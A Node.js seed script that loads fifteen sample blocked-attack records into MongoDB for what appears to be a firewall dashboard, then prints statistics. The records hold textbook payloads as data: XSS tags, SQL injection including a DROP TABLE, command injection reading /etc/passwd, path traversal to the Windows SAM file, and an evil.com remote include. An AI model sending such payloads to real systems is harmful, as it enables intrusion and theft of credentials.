const mongoose = require('mongoose');
const Attack = require('./models/Attack');
require('dotenv').config();

const sampleAttacks = [
  {
    attackType: 'XSS',
    severity: 'HIGH',
    sourceIP: '192.168.1.100',
    targetEndpoint: '/api/users',
    payload: '<script>alert("XSS")</script>',
    ruleId: '941100',
    blocked: true,
    userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
    timestamp: new Date(Date.now() - 2 * 60 * 60 * 1000) // 2 hours ago
  },
  {
    attackType: 'SQLi',
    severity: 'CRITICAL',
    sourceIP: '203.0.113.45',
    targetEndpoint: '/api/auth/login',
    payload: "admin' OR '1'='1",
    ruleId: '942100',
    blocked: true,
    userAgent: 'curl/7.68.0',
    timestamp: new Date(Date.now() - 5 * 60 * 60 * 1000) // 5 hours ago
  },
  {
    attackType: 'XSS',
    severity: 'HIGH',
    sourceIP: '198.51.100.23',
    targetEndpoint: '/api/users/search',
    payload: '<img src=x onerror=alert(1)>',
    ruleId: '941110',
    blocked: true,
    userAgent: 'Mozilla/5.0 (X11; Linux x86_64)',
    timestamp: new Date(Date.now() - 1 * 60 * 60 * 1000) // 1 hour ago
  },
  {
    attackType: 'RCE',
    severity: 'CRITICAL',
    sourceIP: '10.0.0.50',
    targetEndpoint: '/api/upload',
    payload: '; ls -la; cat /etc/passwd',
    ruleId: '932100',
    blocked: true,
    userAgent: 'python-requests/2.25.1',
    timestamp: new Date(Date.now() - 10 * 60 * 60 * 1000) // 10 hours ago
  },
  {
    attackType: 'LFI',
    severity: 'HIGH',
    sourceIP: '172.16.0.100',
    targetEndpoint: '/download',
    payload: '../../../etc/passwd',
    ruleId: '930100',
    blocked: true,
    userAgent: 'curl/7.58.0',
    timestamp: new Date(Date.now() - 3 * 60 * 60 * 1000) // 3 hours ago
  },
  {
    attackType: 'SQLi',
    severity: 'CRITICAL',
    sourceIP: '203.0.113.45',
    targetEndpoint: '/api/users',
    payload: "1' UNION SELECT NULL,NULL,NULL--",
    ruleId: '942200',
    blocked: true,
    userAgent: 'sqlmap/1.5',
    timestamp: new Date(Date.now() - 6 * 60 * 60 * 1000) // 6 hours ago
  },
  {
    attackType: 'XSS',
    severity: 'MEDIUM',
    sourceIP: '192.168.1.100',
    targetEndpoint: '/search',
    payload: '<svg onload=alert(1)>',
    ruleId: '941160',
    blocked: true,
    userAgent: 'Mozilla/5.0',
    timestamp: new Date(Date.now() - 30 * 60 * 1000) // 30 minutes ago
  },
  {
    attackType: 'RFI',
    severity: 'HIGH',
    sourceIP: '198.51.100.77',
    targetEndpoint: '/include',
    payload: 'http://evil.com/shell.txt',
    ruleId: '931100',
    blocked: true,
    userAgent: 'curl/7.68.0',
    timestamp: new Date(Date.now() - 12 * 60 * 60 * 1000) // 12 hours ago
  },
  {
    attackType: 'SQLi',
    severity: 'CRITICAL',
    sourceIP: '10.0.0.55',
    targetEndpoint: '/api/products',
    payload: "1' AND (SELECT * FROM users)--",
    ruleId: '942300',
    blocked: true,
    userAgent: 'Havij 1.17',
    timestamp: new Date(Date.now() - 15 * 60 * 60 * 1000) // 15 hours ago
  },
  {
    attackType: 'XSS',
    severity: 'HIGH',
    sourceIP: '192.168.1.105',
    targetEndpoint: '/comment',
    payload: '<iframe src=javascript:alert(1)>',
    ruleId: '941180',
    blocked: true,
    userAgent: 'Mozilla/5.0',
    timestamp: new Date(Date.now() - 4 * 60 * 60 * 1000) // 4 hours ago
  },
  {
    attackType: 'Other',
    severity: 'LOW',
    sourceIP: '172.16.0.120',
    targetEndpoint: '/',
    payload: 'Automated scan attempt',
    ruleId: '920100',
    blocked: true,
    userAgent: 'Nmap Scripting Engine',
    timestamp: new Date(Date.now() - 20 * 60 * 60 * 1000) // 20 hours ago
  },
  {
    attackType: 'RCE',
    severity: 'CRITICAL',
    sourceIP: '203.0.113.88',
    targetEndpoint: '/api/execute',
    payload: '$(whoami)',
    ruleId: '932150',
    blocked: true,
    userAgent: 'python-requests/2.26.0',
    timestamp: new Date(Date.now() - 8 * 60 * 60 * 1000) // 8 hours ago
  },
  {
    attackType: 'SQLi',
    severity: 'HIGH',
    sourceIP: '192.168.1.200',
    targetEndpoint: '/api/orders',
    payload: "'; DROP TABLE users--",
    ruleId: '942400',
    blocked: true,
    userAgent: 'curl/7.68.0',
    timestamp: new Date(Date.now() - 7 * 60 * 60 * 1000) // 7 hours ago
  },
  {
    attackType: 'XSS',
    severity: 'MEDIUM',
    sourceIP: '198.51.100.99',
    targetEndpoint: '/profile',
    payload: '<body onload=alert(1)>',
    ruleId: '941120',
    blocked: true,
    userAgent: 'Mozilla/5.0',
    timestamp: new Date(Date.now() - 45 * 60 * 1000) // 45 minutes ago
  },
  {
    attackType: 'LFI',
    severity: 'MEDIUM',
    sourceIP: '10.0.0.75',
    targetEndpoint: '/view',
    payload: '../../windows/system32/config/sam',
    ruleId: '930110',
    blocked: true,
    userAgent: 'curl/7.58.0',
    timestamp: new Date(Date.now() - 9 * 60 * 60 * 1000) // 9 hours ago
  }
];

const addSampleAttacks = async () => {
  try {
    await mongoose.connect(process.env.MONGO_URI);
    console.log('✅ Connected to MongoDB');

    // Clear existing attacks (optional)
    const count = await Attack.countDocuments();
    console.log(`Current attacks in database: ${count}`);

    // Add sample attacks
    await Attack.insertMany(sampleAttacks);

    console.log(`\n🎉 Successfully added ${sampleAttacks.length} sample attacks!\n`);

    // Show statistics
    const stats = {
      total: await Attack.countDocuments(),
      xss: await Attack.countDocuments({ attackType: 'XSS' }),
      sqli: await Attack.countDocuments({ attackType: 'SQLi' }),
      rce: await Attack.countDocuments({ attackType: 'RCE' }),
      lfi: await Attack.countDocuments({ attackType: 'LFI' }),
      rfi: await Attack.countDocuments({ attackType: 'RFI' }),
      other: await Attack.countDocuments({ attackType: 'Other' }),
      critical: await Attack.countDocuments({ severity: 'CRITICAL' }),
      high: await Attack.countDocuments({ severity: 'HIGH' }),
      medium: await Attack.countDocuments({ severity: 'MEDIUM' }),
      low: await Attack.countDocuments({ severity: 'LOW' })
    };

    console.log('Attack Statistics:');
    console.log('==================');
    console.log(`Total Attacks: ${stats.total}`);
    console.log(`\nBy Type:`);
    console.log(`  XSS: ${stats.xss}`);
    console.log(`  SQLi: ${stats.sqli}`);
    console.log(`  RCE: ${stats.rce}`);
    console.log(`  LFI: ${stats.lfi}`);
    console.log(`  RFI: ${stats.rfi}`);
    console.log(`  Other: ${stats.other}`);
    console.log(`\nBy Severity:`);
    console.log(`  Critical: ${stats.critical}`);
    console.log(`  High: ${stats.high}`);
    console.log(`  Medium: ${stats.medium}`);
    console.log(`  Low: ${stats.low}`);

    process.exit(0);
  } catch (error) {
    console.error('❌ Error adding sample attacks:', error);
    process.exit(1);
  }
};

addSampleAttacks();
